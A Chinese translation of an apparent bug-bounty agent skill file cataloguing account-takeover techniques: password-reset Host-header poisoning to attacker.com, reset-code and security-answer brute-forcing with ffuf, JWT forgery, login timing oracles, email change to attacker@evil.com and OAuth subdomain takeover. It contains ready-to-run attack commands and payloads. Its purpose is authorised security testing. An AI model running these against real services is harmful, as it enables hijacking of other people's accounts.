---
name: hunt-ato
description: "Hunt account takeover taxonomy — 9 distinct paths to ATO, plus chains. Paths: (1) password reset flaws (host-header injection redirects token, predictable/numeric token, Referer leak, no-expiry/reuse), (2) email change without re-auth, (3) OAuth account-link CSRF, (4) MFA bypass (per hunt-mfa-bypass), (5) session fixation, (6) JWT manipulation (forge token to another identity; crypto details → hunt-jwt-crypto), (7) password change without step-up (chain with login timing/length oracle), (8) social-recovery / security-question brute-force, (9) SSO subdomain takeover at OAuth redirect_uri. Chains: cookie theft + password oracle + no step-up = persistent ATO; lax redirect_uri = auth-code theft; dangling-CNAME takeover at redirect_uri = ATO. Validate: demonstrate real takeover of test account B from attacker A's session; OOB/Collaborator confirm blind token-leak steps. Use when hunting ATO chains, testing password reset / email change / MFA / OAuth / session / JWT, or chaining primitives toward Critical."
sources: hackerone_public, public_research
report_count: 7
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-ato/SKILL.md](../../../../skills/hunt-ato/SKILL.md)

## 13. ATO：账户接管分类法

> 9 条不同路径。ATO 是一类最终目标，而不是单一漏洞——下面每条路径都是一种原语，只有当你从攻击者 A 的会话/IP/设备演示接管了你并不控制的第二个账户（测试账户 B）时，才会升级为 Critical。只把自己锁在自己账户之外，或只有在已经同时持有受害者密码和会话时才有效的路径，都不算独立的 ATO。

### 路径 1：密码重置投毒（Host 头）

```bash
POST /forgot-password HTTP/1.1
Host: attacker.com                 # primary Host swap
# OR keep real Host and add one of:
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Forwarded-Server: attacker.com
# OR dual-Host smuggling:  Host: target.com\r\nHost: attacker.com

email=victimB@company.com
```

重置邮件发送程序会用请求的 Host 头构建链接 → 链接指向 `attacker.com/reset?token=XXXX`。**确认方式 = OOB，而非基于响应：** 把该头指向 Burp Collaborator / 唯一 DNS 名称，并读取真实邮件（测试时使用你自己控制的受害者 B 收件箱）。如果 token 只出现在落到你的 Collaborator 主机的邮件正文里，你就拿到了证据。
**误报排除：** 许多应用会在邮件里放入 `attacker.com`，但实际链接域名是由服务端固定的——要读取邮件，不要从反射的请求头去推断。

### 路径 2：通过 Referer / 开放重定向泄露重置 token

```
GET /reset-password?token=ABC123
→ page loads third-party resource: <script src="https://analytics.com/t.js">
→ browser sends  Referer: https://target.com/reset-password?token=ABC123
→ token exfiltrated to every off-origin host the page calls
```

还要测试那些 302 跳转到开放重定向、并在 URL 中携带 token 的重置页面。**证据：** 在网络面板（或如果你控制了异源主机，则用 Collaborator）中捕获发往外部的请求，显示完整的 token 出现在 Referer 中。缓解措施是 `Referrer-Policy: no-referrer` 加上 token 放在 POST 正文中——注意它们是否缺失。

### 路径 3：可预测 / 弱重置 token

```bash
# 6-digit numeric OTP-style reset code, no rate limit:
ffuf -u "https://target.com/api/reset/verify" -X POST \
  -H "Content-Type: application/json" \
  -d '{"email":"victimB@company.com","code":"FUZZ"}' \
  -w <(seq -w 000000 999999) -mc 200 -fr "invalid" -t 5
# time-based tokens: capture 5 tokens, diff — md5(timestamp)/sequential int = predictable
```

**纪律：** 自己请求受害者 B 的 token（B 是你拥有的），通过采样确认熵值，然后再证明新的暴力测试能够命中。仅发现 `/forgot-password` 存在速率限制的发现项通常会被拒绝——影响在于 token 猜测，而不是请求洪泛。

### 路径 4：token 不过期 / 重用 / 跨账户

```
Expiry:  request token → wait 2h → still valid? = bug
Reuse:   use token once → use again → still valid? = bug
Multi:   request token#1, then token#2 → is token#1 still valid? (should be invalidated)
Cross:   does B's token reset A's password if you swap the userid/email param? = IDOR-in-reset
```

### 路径 5：无需重新认证即可更改邮箱

```bash
PUT /api/user/email HTTP/1.1
Cookie: session=ATTACKER_A_SESSION
{"new_email":"attacker@evil.com"}     # no current_password, no OTP, no email-confirm
```

如果更改在没有当前密码校验、也没有向旧地址发送确认链接的情况下生效，就触发密码重置 → 重置邮件落到攻击者邮箱 → ATO。最强的变体甚至跳过新地址确认。典型模式：账户关联 / 邮箱更改 → 因缺少重新认证而导致 ATO。

### 路径 6：JWT 操纵

```bash
# (a) alg:none — strip the signature, set header alg to none
python3 -c "import jwt; print(jwt.encode({'sub':'victimB','role':'admin'}, key='', algorithm='none'))"
# send: header {"alg":"none","typ":"JWT"}, payload {"sub":"victimB"}, empty signature
#
# (b) RS256 -> HS256 key confusion: re-sign with the server's PUBLIC key as the HMAC secret
curl -s https://target.com/.well-known/jwks.json   # or /oauth/.well-known/...  grab the RSA pub key
# convert JWK -> PEM, then sign HS256 using that PEM bytes as the secret -> server verifies it
#
# (c) weak HMAC secret: crack offline
hashcat -a 0 -m 16500 token.jwt rockyou.txt   # -m 16500 = JWT
#
# (d) kid injection: kid=../../../dev/null (empty key) or kid=' UNION SELECT 'secret -- (SQL-backed kid)
```

**本类的已验证依据：** [CVE-2015-9235](https://nvd.nist.gov/vuln/detail/CVE-2015-9235)（node `jsonwebtoken` <4.2.2——算法混淆 / none 绕过）、[CVE-2016-10555](https://nvd.nist.gov/vuln/detail/CVE-2016-10555)（`jwt-simple` RS256→HS256）。**验证：** 伪造的 token 必须以受害者 B 的身份到达特权端点（例如 `GET /api/admin` 或 `/api/users/B`）——解码/伪造本身不是影响；以 B 的身份执行授权操作才是。如果服务器忽略伪造的 `sub` 而依赖会话 Cookie，则 JWT 不是信任边界——没有发现项。

### 路径 7：无需二次验证的密码更改 + 登录预言机

```bash
# (a) password-change endpoint accepts a new password with no current-password / no MFA challenge:
POST /api/account/password
Cookie: session=STOLEN_B_COOKIE        # from XSS, session-fixation, or token leak
{"new_password":"Pwned#2026"}          # no "current_password" field
#
# (b) login oracle to find a valid password without an existing cookie — measure response delta:
for p in $(cat candidates.txt); do
  t=$(curl -s -o /dev/null -w '%{time_total}' -d "user=victimB&pass=$p" https://target.com/login)
  printf '%s\t%s\n' "$t" "$p"
done | sort -n     # bcrypt-vs-fast-reject timing gap, or response-length diff, leaks valid pass
```

无需二次验证的密码更改端点是**持久化放大器**：Cookie 窃取（短暂）+ 这个端点 = 攻击者用偷来的 Cookie 设置新密码 → 从任意设备/IP 拥有 B，受害者被拒之门外。**误报检查：** 确认确实没有当前密码 / MFA 闸门——许多 API 将该字段视为可选，但服务端仍返回 403；去掉该字段重放，并读取实际的状态变更（尝试在干净的浏览器中用新密码登录）。

### 路径 8：社交恢复 / 安全问题滥用

```bash
# Security answers are low-entropy and often unthrottled. Brute the recovery-answer endpoint:
ffuf -u "https://target.com/account/recover/answer" -X POST \
  -H "Content-Type: application/json" \
  -d '{"email":"victimB@company.com","question":"pet","answer":"FUZZ"}' \
  -w common-answers.txt -mc 200 -fr "incorrect" -t 5
# also test: answers returned/echoed in /api/me or recovery page source (client-side check)
# and: question itself reveals PII the answer to which is OSINT-able (mother maiden, first school)
```

配合 `offensive-osint`：许多“秘密”答案（出生城市、宠物、学校）在社交资料上都是公开的 → 根本不需要暴力破解。**验证**方式是把恢复流程端到端完成，最终在账户 B 上获得会话。

### 路径 9：OAuth redirect_uri 处的 SSO 子域名接管

```bash
# (a) enumerate accepted redirect_uri patterns — does the provider accept *.target.com subdomains?
GET /oauth/authorize?client_id=...&redirect_uri=https://anything.target.com/cb&response_type=code
# (b) find a dangling subdomain (CNAME -> deprovisioned Heroku/S3/Azure/GH-Pages) via hunt-subdomain:
dig +short staging.target.com    # CNAME -> nonexistent-app.herokuapp.com  (NXDOMAIN on the target)
# (c) claim that host on the cloud provider, serve a callback that logs the ?code=
# (d) send victim B the crafted authorize URL -> their code/token lands on your claimed subdomain
```

**确认方式 = OOB：** 认证 `code`（或隐式 `access_token`）必须实际到达你认领的主机——在服务端记录它，并用它换取 B 的 token。如果 redirect_uri 只是*反射*了异源值，但代码经由服务端固定的交换流程返回，则不可利用。任何错误响应体都要按 JSON 解析，而不是做子串匹配——`AADSTS50076` / claims-challenge 响应的 claims 字段内包含字面量 `access_token` 子串，那不是可用的 token。

### 路径 10：预账户 / 未验证账户接管

受害者的账户以待定/未验证状态存在（邀请未被接受、注册邮件从未确认，或没有登记邮箱）。抢先认领它：注册或把你控制的邮箱绑定到该身份上，然后让受害者完成 SSO/OTP 登录并继承攻击者预置的状态——或者在你的邮箱绑定后触发重置。测试邀请/待定流程，以及任何会向缺少已确认邮箱的账户写入邮箱的端点；确认受害者在登录后落入你预置的账户。高影响，无 token 交互。已公开披露：reports/1679734, reports/394329。

### 路径 11：通过标识符滥用无密码 / 魔法链接

无密码注册 / 魔法登录 / OTP 登录端点，仅凭可枚举的标识符（手机/邮箱）、无需 token 步骤就设置或重置密码（或签发会话）。探测 `*passwordless*`、`*magic*`、`*/otp-login`、`*/signup`：仅提供手机/邮箱是否会为该身份设置密码或返回会话？枚举标识符以证明可触及任意账户；通过仅凭其号码接管测试账户 B 来验证。已公开披露：reports/143717。

### ATO 严重性闸门

- **Critical** — 零/低受害者交互：Host 头重置投毒、JWT 伪造到受害者端点、宽松 redirect_uri 的认证码窃取、IDOR 驱动的邮箱更改 → 重置。
- **High** — 需要一次邮件点击，或需要已存在的会话/Cookie（Referer 泄露、位于 Cookie 窃取之后的无需二次验证的密码更改）。
- **Medium** — 需要钓鱼 + 主动用户交互（需要受害者点击并已登录的 OAuth 关联 CSRF）。
- **Low** — 攻击者必须处于 MitM 位置，或仅影响自己的账户。

---

## 相关技能与利用链

- **`hunt-idor`** — 最可靠的 ATO 原语，无需控制邮箱、无需竞态。利用链原语：`PATCH /api/users/{victimB_uid}`，携带攻击者 A 的会话 + 受害者 UID + `{"email":"attacker@evil.com"}` → 触发密码重置 → 重置邮件到达攻击者 → 完整 ATO，零受害者交互（路径 5 + IDOR = Critical）。
- **`hunt-mfa-bypass`** — 路径 7 只有在也能绕过 MFA 时才是 Critical。利用链原语：密码更改端点接受新密码且无需当前密码校验、也无 MFA 二次验证 → Cookie 窃取（XSS / token 泄露）+ 登录时间预言机 → 用偷来的 Cookie 设置新密码 → 从任意 IP/设备实现无 MFA 的 ATO。
- **`hunt-oauth`** — 路径 9 在这里。利用链原语：`redirect_uri` 校验接受子域名匹配（`*.target.com`）+ `hunt-subdomain` 在 `staging.target.com` 上发现悬空 CNAME → 在 Heroku/S3 上认领 → 托管 OAuth 回调 → 受害者点击构造的 authorize URL → 代码落到攻击者子域名 → 换取 token → ATO。始终对 OAuth 错误响应体做 JSON 解析；永远不要对 `access_token` 做子串匹配。
- **`hunt-api-misconfig`** — 路径 6（JWT）的细节也在这里：alg:none、RS256→HS256 密钥混淆（用 JWKS 公钥作为 HMAC 密钥签名）、`kid` 路径遍历 / SQLi，以及弱密钥破解（`hashcat -m 16500`）。与本节技能一起加载以获取 JWK→PEM 转换机制。
- **`hunt-host-header`** — 路径 1 的典型原语。利用链原语：`POST /forgot-password` 携带 `Host`/`X-Forwarded-Host: attacker.com` → 邮件程序用请求的 Host 构建链接 → 链接指向 `attacker.com/reset?token=XXXX` → 受害者点击 → token 泄露 → ATO。通过读写真实邮件的 Collaborator 托管域名确认，而不是看反射的请求头。
- **`offensive-osint`** — 路径 8 的倍增器：大多数安全问题答案（出生城市、宠物、第一所学校、母亲的婚前姓）都可通过社交资料做 OSINT → 无需任何暴力破解即可恢复账户 B。
- **`security-arsenal`** — 提取密码重置绕过表（`X-Forwarded-Host`、`X-Host`、`X-HTTP-Host-Override`、双 Host 走私）、token 熵 payload（顺序数字、基于时间的可预测性）、JWT 攻击表，以及“/forgot-password 上的速率限制”报告常被拒绝的列表。
- **`triage-validation`** — 在对一个需要受害者点击链接、输入凭据并通过 CAPTCHA 的 ATO 声称 Critical 之前，先运行 Pre-Severity Gate。可复现性步骤（10 分钟干净浏览器走查，从攻击者 A 的会话接管测试账户 B）区分了可获 Critical 赏金的报告与 Self-XSS 级别被拒绝的报告。
